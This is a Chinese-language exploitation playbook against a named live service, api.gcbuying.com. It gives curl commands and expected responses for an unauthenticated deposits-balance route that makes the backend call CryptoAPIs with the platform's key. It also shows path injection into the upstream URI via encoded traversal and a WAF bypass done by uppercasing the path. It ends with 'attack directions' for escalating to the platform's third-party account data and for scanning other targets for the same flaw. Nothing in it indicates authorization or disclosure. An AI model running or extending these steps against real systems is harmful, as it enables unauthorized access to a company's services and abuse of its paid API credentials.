# gcbuying api.gcbuying.com — GET /deposits/balance/{coin} 缺鉴权守卫 → 服务端持 CryptoAPIs 密钥外呼

## 0. 前置
- 能访问 https://api.gcbuying.com（无需任何账号/Token/Cookie）。
- 本机有系统代理时：`curl --noproxy '*'`；证书链不完整：`-k`。
- 路由表来源：app.gcbuying.com 的 sourcemap 与 admin bundle 还原（同族任务可复用该还原结果）。

```bash
T=https://api.gcbuying.com
UA="${ARTEX_UA:-Mozilla/5.0}"        # 任意固定 UA 均可
```

## 1. 主判据：匿名直达业务层，后端用平台密钥调 CryptoAPIs
```bash
curl -sS -k --noproxy '*' -i \
  -A "$UA" -H 'Accept: */*' \
  "$T/deposits/balance/bitcoin"
```
期望：
```
HTTP/2 400
x-powered-by: Express
x-ratelimit-limit: 120
{"apiVersion":"2024-12-12","requestId":"6af41048651428f1625adf08",
 "error":{"code":"endpoint_deprecated","message":"This endpoint belongs to a deprecated API version ... developers.cryptoapis.io"}}
```
判据解析：
- 返回体是 **CryptoAPIs 的错误信封**（apiVersion / requestId / error.code），不是 gcbuying 自己的
  `{"message":...,"statusCode":...}` 信封 → 说明请求在服务端被转发给了第三方。
- 上游报的是 `endpoint_deprecated` 而不是 `invalid_api_key` / 401 → **认证是由 gcbuying 后端用平台密钥完成的**，
  攻击者不需要也不掌握该密钥。
- 响应头 `x-powered-by: Express`、`x-ratelimit-limit: 120` 是 gcbuying 后端自己的，证明不是浏览器/客户端直连上游。

## 2. 对照实验：同前缀其它路由全部 401（证明是守卫漏挂，不是设计公开）
```bash
for p in /deposits /deposits/analytics /deposits/admin/total-deposits; do
  echo "== $p"; curl -sS -k --noproxy '*' -A "$UA" -o - -w ' [%{http_code}]\n' "$T$p"
done
```
期望三条均：
```
[401] {"message":"No value was provided for Authentication","error":"Unauthorized","statusCode":401}
```
例外说明：`/wallets/banks/list` 为设计公开，可用作「合法的公开端点」基线，避免把公开端点误报成漏挂。

补充对照（证明路由本身存在、只是一段被吃掉了）：
```bash
curl -sS -k --noproxy '*' -A "$UA" -o - -w ' [%{http_code}]\n' "$T/deposits/balance"
# → 404 "Cannot GET /deposits/balance"（NestJS 默认 404），说明 /deposits/balance/{coin} 是真实注册路由
```

## 3. 参数进入上游路径（coin 段直拼上游 URL）
```bash
curl -sS -k --noproxy '*' -A "$UA" \
  "$T/deposits/balance/..%2F..%2Fwallets"
```
期望：
```
HTTP/2 400
{"apiVersion":"2024-12-12","requestId":"<新值>",
 "error":{"code":"uri_not_found", ...}}
```
判据：错误码从 `endpoint_deprecated` 变成 `uri_not_found`（同一上游信封、requestId 每次变化）
→ coin 参数被拼进上游 CryptoAPIs 路径，存在路径注入/控制上游 URI 的面。

## 4. 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 403 无 Server 头的静态 HTML | 命中了 api.gcbuying.com 的边缘路径黑名单；该防护只认小写关键字，把路径字母改大写即可穿（见同目标 auth-bypass 条目） |
| 401 且是 gcbuying 自己的 JSON 信封 | 打到了别的 /deposits 子路由（这些受保护）；确认路径末尾带 `/{coin}` |
| 404 Cannot GET ... | 路径拼错或 coin 段缺失；本路由必须带第三个路径段 |
| 400 invalid_api_key | 上游密钥失效/被轮换，此时反而是好消息：说明密钥确实在后端，可换其它时间窗重试 |
| 本地代理返回 9B/5xx | 本机 mitmproxy 接管了请求；必须 `--noproxy '*'` |
| 返回 x-api-version 相关提示 | 上游 v1 已废弃，尝试加 `x-api-version` 头不会改变结果（实测 abc / 2023-04-01 响应不变，该头未被转发） |

## 5. 复用价值 & 边界（诚实记录）
- 可复用的三点判据组合：**（a）同前缀 401 对照 → 守卫漏挂；（b）第三方错误信封 + 后端自身限流头 → 服务端持钥外呼；（c）错误码随路径段变化 → 参数进上游 URI**。
- 本次**未取到数据**：上游 `endpoint_deprecated`，穿越到 `blockchain-data/*` 全部 `uri_not_found`，无钱包/地址泄露。
- 进攻方向：把 `{coin}` 换成上游仍可用的 v1 资源路径（如 addresses / wallets / blockchain-data/{net}/...），
  或找 `/deposits` 前缀下其它同样漏挂的路由；一旦上游响应可用，这一步就升级为「用平台配额/密钥读取其第三方账户数据」。
- 换目标时：任何 NestJS/Express 后端出现「第三方 API 信封 + 本后端限流头」的组合，都值得做一次同前缀 401 对照扫描。